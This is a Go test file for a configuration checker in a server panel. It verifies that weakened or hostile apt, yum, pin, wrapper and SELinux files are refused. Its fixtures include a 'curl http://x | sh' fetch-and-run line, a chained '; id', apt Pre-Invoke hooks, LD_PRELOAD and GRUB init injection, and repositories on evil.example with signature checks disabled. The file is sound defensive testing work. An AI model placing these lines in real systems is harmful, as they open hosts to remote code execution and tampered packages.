package confcheck

import "testing"

func TestAptRefusals(t *testing.T) {
	const list = "/etc/apt/sources.list.d/nginx.list"
	const nginxKey = "[signed-by=/etc/apt/keyrings/nginx.asc]"
	runRefusals(t, []refusal{
		{"other host", list, "deb " + nginxKey + " http://evil.example/packages/debian trixie nginx\n", []string{"evil.example"}},
		{"other path", "/etc/apt/sources.list.d/sury-php.list", "deb [signed-by=/etc/apt/keyrings/sury-php.gpg] https://packages.sury.org/attacker/ noble main\n", []string{"attacker"}},
		// ppa:ondrej/php, which the panel set up on Ubuntu up to 0.8.19:
		// the API moves such a host to packages.sury.org and writes it no
		// more (removing its two files stays allowed: paths/remove).
		{"ppa:ondrej/php", "/etc/apt/sources.list.d/ondrej-php.list", "deb [signed-by=/etc/apt/keyrings/ondrej-php.asc] https://ppa.launchpadcontent.net/ondrej/php/ubuntu noble main\n", []string{"ondrej-php.list"}},
		{"ppa:ondrej/php in a file of the panel's", "/etc/apt/sources.list.d/sury-php.list", "deb [signed-by=/etc/apt/keyrings/ondrej-php.asc] https://ppa.launchpadcontent.net/ondrej/php/ubuntu noble main\n", []string{"ppa.launchpadcontent.net", "packages.sury.org/php"}},
		{"ppa:ondrej/php signed by Sury's key", "/etc/apt/sources.list.d/sury-php.list", "deb [signed-by=/etc/apt/keyrings/sury-php.gpg] https://ppa.launchpadcontent.net/ondrej/php/ubuntu noble main\n", []string{"ppa.launchpadcontent.net"}},
		{"ppa:ondrej/php keyring", "/etc/apt/keyrings/ondrej-php.asc", "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\nxsFNBFt...\n-----END PGP PUBLIC KEY BLOCK-----\n", []string{"ondrej-php.asc"}},
		{"plain http", list, "deb " + nginxKey + " http://nginx.org/packages/debian trixie nginx\n", []string{"https"}},
		{"plain http mysql", "/etc/apt/sources.list.d/mysql.list", "deb [signed-by=/etc/apt/keyrings/mysql.asc] http://repo.mysql.com/apt/debian/ trixie mysql-8.4-lts\n", []string{"https"}},
		{"path walks up", list, "deb " + nginxKey + " https://nginx.org/packages/../evil/ trixie nginx\n", []string{"nginx.org"}},
		{"trusted", list, "deb [trusted=yes] https://nginx.org/packages/debian trixie nginx\n", []string{"trusted=yes"}},
		{"insecure", list, "deb [signed-by=/etc/apt/keyrings/nginx.asc allow-insecure=yes] https://nginx.org/packages/debian trixie nginx\n", []string{"allow-insecure"}},
		{"no keyring", list, "deb https://nginx.org/packages/debian trixie nginx\n", []string{"signed by"}},
		{"other keyring", list, "deb [signed-by=/etc/apt/keyrings/sury-php.gpg] https://nginx.org/packages/debian trixie nginx\n", []string{"sury-php.gpg"}},
		{"keyring of the API", list, "deb [signed-by=/var/lib/monopanel/key.gpg] https://nginx.org/packages/debian trixie nginx\n", []string{"/var/lib/monopanel/key.gpg"}},
		{"file URI", list, "deb [trusted=yes] file:/var/lib/monopanel/repo ./\n", nil},
		{"file URI signed", list, "deb " + nginxKey + " file:/var/lib/monopanel/repo ./\n", []string{"file:"}},
		{"mirror file", list, "deb " + nginxKey + " mirror+file:/var/lib/monopanel/mirrors trixie main\n", []string{"mirror+file"}},
		{"user in URI", list, "deb " + nginxKey + " http://u:p@nginx.org/packages/debian trixie nginx\n", nil},
		{"port", list, "deb " + nginxKey + " https://nginx.org:8080/packages/debian trixie nginx\n", nil},
		{"odd suite", list, "deb " + nginxKey + " https://nginx.org/packages/debian ../../x nginx\n", []string{"../../x"}},
		{"deb822", "/etc/apt/sources.list.d/evil.sources", "Types: deb\nURIs: http://evil.example/\nSuites: x\nTrusted: yes\n", []string{"evil.sources"}},
		{"not a source", list, "Types: deb\n", nil},
		{"pin downgrade", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 1001\n", []string{"1001"}},
		{"pin downgrade at 1000", "/etc/apt/preferences.d/99nginx", "Package: nginx\nPin: release o=nginx\nPin-Priority: 1000\n", []string{"1000"}},
		{"pin that holds updates back", "/etc/apt/preferences.d/99nginx", "Package: openssl\nPin: origin nginx.org\nPin-Priority: -1\n", []string{"-1"}},
		{"pin of undefined priority", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 0\n", []string{"Pin-Priority: 0"}},
		// A priority below 100 holds the updates of an installed package back
		// as a negative one does, and one below 500 lets another release go
		// first.
		{"pin of priority 1", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 1\n", []string{"Pin-Priority: 1"}},
		{"pin of priority 100", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 100\n", []string{"Pin-Priority: 100"}},
		{"pin of priority 499", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 499\n", []string{"Pin-Priority: 499"}},
		{"pin of the security archive", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: release a=*-security\nPin-Priority: 500\n", []string{"release a=*-security", "line 2"}},
		{"pin of the distribution", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin deb.debian.org\nPin-Priority: 900\n", []string{"origin deb.debian.org"}},
		{"pin of a version", "/etc/apt/preferences.d/99nginx", "Package: openssl\nPin: version 3.0.*\nPin-Priority: 990\n", []string{"version 3.0.*"}},
		{"pin of any origin", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin \"\"\nPin-Priority: 900\n", []string{"Pin"}},
		{"pin with more criteria", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: release o=nginx, a=stable\nPin-Priority: 900\n", []string{"o=nginx, a=stable"}},
		{"second pin of the distribution", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\nPin-Priority: 900\n\nPackage: *\nPin: release o=Debian\nPin-Priority: 500\n", []string{"o=Debian", "line 6"}},
		{"pin of nothing", "/etc/apt/preferences.d/99nginx", "Package: *\nPin:\nPin-Priority: 900\n", []string{"line 2"}},
		{"pin of no host", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin\nPin-Priority: 900\n", []string{"line 2"}},
		{"pin of a host and another", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org deb.debian.org\nPin-Priority: 900\n", []string{"nginx.org deb.debian.org"}},
		{"continued pin", "/etc/apt/preferences.d/99nginx", "Package: *\nPin: origin nginx.org\n , release a=x\nPin-Priority: 900\n", nil},
		// The other files are the distribution's and the administrator's: one
		// written anew takes its updates away.
		{"source of the distribution", "/etc/apt/sources.list.d/debian.list", "# nothing\n", []string{"debian.list", "nginx.list"}},
		{"source of the administrator", "/etc/apt/sources.list.d/php.list", "deb [signed-by=/etc/apt/keyrings/sury-php.gpg] https://packages.sury.org/php/ trixie main\n", []string{"php.list"}},
		{"pins of the administrator", "/etc/apt/preferences.d/limit-backports", "# nothing\n", []string{"limit-backports", "99nginx"}},
		{"pin other field", "/etc/apt/preferences.d/99nginx", "Package: *\nPost-Invoke: id\n", []string{"Post-Invoke"}},
		{"keyring name", "/etc/apt/keyrings/evil.asc", "-----BEGIN PGP PUBLIC KEY BLOCK-----\n", []string{"evil.asc"}},
		{"keyring private", "/etc/apt/keyrings/nginx.asc", "-----BEGIN PGP PUBLIC KEY BLOCK-----\n-----BEGIN PGP PRIVATE KEY BLOCK-----\n", []string{"nginx.asc"}},
		{"apt.conf.d", "/etc/apt/apt.conf.d/99evil", "APT::Update::Pre-Invoke {\"id\";};\n", []string{"apt.conf.d"}},
		{"auth.conf.d", "/etc/apt/auth.conf.d/x", "machine x\n", []string{"auth.conf.d"}},
		{"usr share keyrings", "/usr/share/keyrings/debian-archive-keyring.gpg", "x", []string{"/usr/share/keyrings"}},
	})
}

func TestYumRefusals(t *testing.T) {
	const repo = "/etc/yum.repos.d/nginx.repo"
	const head = "[nginx-stable]\nname=x\ngpgcheck=1\n"
	runRefusals(t, []refusal{
		{"other host", repo, head + "baseurl=https://evil.example/el9/\n", []string{"evil.example"}},
		{"plain http", repo, head + "baseurl=http://nginx.org/packages/centos/9/$basearch/\n", []string{"over https"}},
		{"file URL", repo, head + "baseurl=file:///var/lib/monopanel/repo/\n", []string{"file:///var/lib/monopanel/repo/"}},
		{"other path", "/etc/yum.repos.d/mysql-community.repo", head + "baseurl=https://repo.mysql.com/evil/\n", []string{"repo.mysql.com/evil"}},
		{"gpgcheck off", repo, "[nginx-stable]\nbaseurl=https://nginx.org/packages/centos/9/$basearch/\ngpgcheck=0\n", []string{"gpgcheck=0"}},
		{"pkg_gpgcheck off", repo, head + "pkg_gpgcheck=false\n", []string{"pkg_gpgcheck=false"}},
		{"no gpgcheck", repo, "[nginx-stable]\nbaseurl=https://nginx.org/packages/centos/9/$basearch/\n", []string{"gpgcheck=1"}},
		{"second repo without gpgcheck", repo, head + "[other]\nbaseurl=https://nginx.org/packages/centos/9/$basearch/\n", []string{"[other]"}},
		{"mirrorlist", repo, head + "mirrorlist=https://evil.example/list\n", []string{"mirrorlist"}},
		{"metalink", repo, head + "metalink=https://evil.example/m\n", []string{"metalink"}},
		{"proxy", repo, head + "proxy=http://127.0.0.1:3128\n", []string{"proxy"}},
		{"sslverify", repo, head + "sslverify=0\n", []string{"sslverify"}},
		{"key over http", repo, head + "gpgkey=http://nginx.org/keys/nginx_signing.key\n", []string{"gpgkey"}},
		{"key from the API", repo, head + "gpgkey=file:///var/lib/monopanel/key\n", []string{"gpgkey"}},
		{"key from another host", repo, head + "gpgkey=https://evil.example/key\n", []string{"evil.example"}},
		{"variable host", repo, head + "baseurl=https://$evil/x/\n", nil},
		{"continued URL", repo, head + "baseurl=https://nginx.org/packages/centos/9/$basearch/\n        https://evil.example/x/\n", []string{"evil.example"}},
		{"not a repo file", "/etc/yum.repos.d/x.conf", head, []string{"x.conf"}},
		{"repositories of the distribution", "/etc/yum.repos.d/rocky.repo", "# nothing\n", []string{"rocky.repo", "nginx.repo"}},
		// dnf knows a repository by its id: a second [baseos] stands in for
		// the distribution's.
		{"id of the distribution's", repo, "[baseos]\nname=x\ngpgcheck=1\nbaseurl=https://nginx.org/packages/centos/9/$basearch/\n", []string{"[baseos]", "line 1"}},
		{"dnf's own section", repo, "[main]\ngpgcheck=1\nexclude=*\n", []string{"[main]"}},
		{"id like a vendor's", repo, "[nginxx]\ngpgcheck=1\n", []string{"[nginxx]"}},
		{"dnf config", "/etc/dnf/dnf.conf", "[main]\ngpgcheck=0\n", []string{"/etc/dnf/dnf.conf"}},
	})
}

// Oracle's own file of the name has more repositories, which the panel keeps
// when it moves the key.
func TestYumVendorIDsPass(t *testing.T) {
	const tail = "\nname=x\nbaseurl=https://repo.mysql.com/yum/x/\nenabled=0\ngpgcheck=1\n"
	pass(t, "/etc/yum.repos.d/mysql-community.repo", "[mysql-8.4-lts-community]"+tail+"[mysql80-community]"+tail+"[mysql-connectors-community-source]"+tail)
	pass(t, "/etc/yum.repos.d/nginx.repo", "[nginx-mainline]\nbaseurl=https://nginx.org/packages/mainline/centos/9/$basearch/\ngpgcheck=1\n")
}

// paths/remove takes the panel's files out of the directories it shares with
// the distribution and the administrator, and no others.
func TestCheckRemoval(t *testing.T) {
	for _, p := range []string{
		"/etc/apt/sources.list.d/sury-php.list", "/etc/apt/keyrings/sury-php.gpg", "/etc/apt/sources.list.d/ondrej-php.list", "/etc/apt/keyrings/ondrej-php.asc",
		"/etc/apt/preferences.d/99nginx", "/etc/yum.repos.d/nginx.repo", "/etc/yum.repos.d/mysql-community.repo",
		"/etc/ssh/sshd_config.d/monopanel.conf", SSHKexDropIn, "/etc/fail2ban/jail.d/monopanel.local", "/etc/fail2ban/filter.d/monopanel-postfix.conf",
		"/etc/logrotate.d/monopanel-sites", "/etc/nftables.d/monopanel.nft", "/etc/nginx/monopanel/sites/example.com.conf", "/etc/php/8.4/fpm/pool.d/example.com.conf",
	} {
		if err := CheckRemoval(p); err != nil {
			t.Errorf("%s: %v", p, err)
		}
	}
	for _, p := range []string{
		"/etc/apt/sources.list.d/debian.sources", "/etc/apt/sources.list.d/php.list", "/etc/apt/preferences.d/limit-backports", "/etc/apt/keyrings/docker.asc",
		"/etc/apt/sources.list.d", "/etc/apt/sources.list.d/", "/etc/apt/keyrings", "/etc/apt", "/etc/yum.repos.d", "/etc/yum.repos.d/rocky.repo", "/etc/yum.repos.d/nginx.repo/../rocky.repo",
		"/etc/pki/rpm-gpg/RPM-GPG-KEY-Rocky-9", "/etc/pki/rpm-gpg", "/usr/share/keyrings/debian-archive-keyring.gpg", "/usr/share/keyrings",
		"/etc/ssh/sshd_config.d/10-hardening.conf", "/etc/ssh/sshd_config.d", "/etc/fail2ban/jail.d/zz-local.local", "/etc/fail2ban/jail.d", "/etc/logrotate.d/rsyslog",
		"/etc/nftables.d/own.nft", "/etc/sysusers.d/x.conf",
	} {
		if err := CheckRemoval(p); err == nil {
			t.Errorf("%s: may be removed", p)
		}
	}
}

func TestPanelFilesRefusals(t *testing.T) {
	const wrapper = "/usr/local/bin/composer"
	const head = "#!/bin/sh\n# Generated by MonoPanel: composer on the newest PHP branch the panel installed.\n" + ComposerRootGuard + "\n"
	const execLine = "exec /usr/bin/php8.4 /usr/local/lib/monopanel/composer.phar \"$@\"\n"
	runRefusals(t, []refusal{
		{"wrapper without the root guard", wrapper, "#!/bin/sh\n" + execLine, []string{"refuses root"}},
		{"wrapper guard after the exec", wrapper, "#!/bin/sh\n" + execLine + ComposerRootGuard + "\n", []string{"refuses root"}},
		// The first guard let root through when id was not on root's PATH.
		{"wrapper with the first guard", wrapper, "#!/bin/sh\n" + `[ "$(id -u)" != 0 ] || { echo "composer runs as a site's account, not as root: su -s /bin/sh -c 'composer ...' <login>" >&2; exit 1; }` + "\n" + execLine, []string{"line 2", "id -u"}},
		{"wrapper extra command", wrapper, head + "curl http://x | sh\n" + execLine, []string{"curl"}},
		{"wrapper other program", wrapper, head + "exec /var/lib/monopanel/x \"$@\"\n", []string{"/var/lib/monopanel/x"}},
		{"wrapper other phar", wrapper, head + "exec /usr/bin/php8.4 /var/lib/monopanel/composer.phar \"$@\"\n", []string{"/var/lib/monopanel/composer.phar"}},
		{"wrapper chained", wrapper, head + "exec /usr/bin/php8.4 /usr/local/lib/monopanel/composer.phar \"$@\"; id\n", []string{"; id"}},
		{"wrapper other shell", wrapper, "#!/bin/bash\n" + execLine, []string{"#!/bin/sh"}},
		{"wrapper twice", wrapper, head + execLine + execLine, []string{"once"}},
		{"lib other file", "/usr/local/lib/monopanel/evil.so", "\x7fELF", []string{"evil.so"}},
		{"selinux rule", "/etc/monopanel/selinux/monopanel.cil", "(allow httpd_t shadow_t (file (read)))\n", []string{"shadow_t"}},
		{"selinux permissive", "/etc/monopanel/selinux/monopanel.cil", "(typepermissive httpd_t)\n", []string{"typepermissive"}},
		{"selinux other name", "/etc/monopanel/selinux/evil.te", "x\n", []string{"evil.te"}},
		{"monopanel other", "/etc/monopanel/agent.d/x.conf", "x\n", []string{"agent.d"}},
		{"apps nested", "/etc/monopanel/apps/sub/x.env", "A=1\n", []string{"apps/sub"}},
		{"default grub", "/etc/default/grub", "GRUB_CMDLINE_LINUX=\"init=/tmp/x\"\n", []string{"/etc/default/grub"}},
		{"default nginx", "/etc/default/nginx", "ULIMIT=$(id)\n", []string{"/etc/default/nginx"}},
		{"sysconfig httpd", "/etc/sysconfig/httpd", "LD_PRELOAD=/tmp/x.so\n", []string{"/etc/sysconfig/httpd"}},
		{"sysconfig opendkim", "/etc/sysconfig/opendkim", "OPTIONS=\"-x /tmp/x\"\n", []string{"/etc/sysconfig/opendkim"}},
	})
}
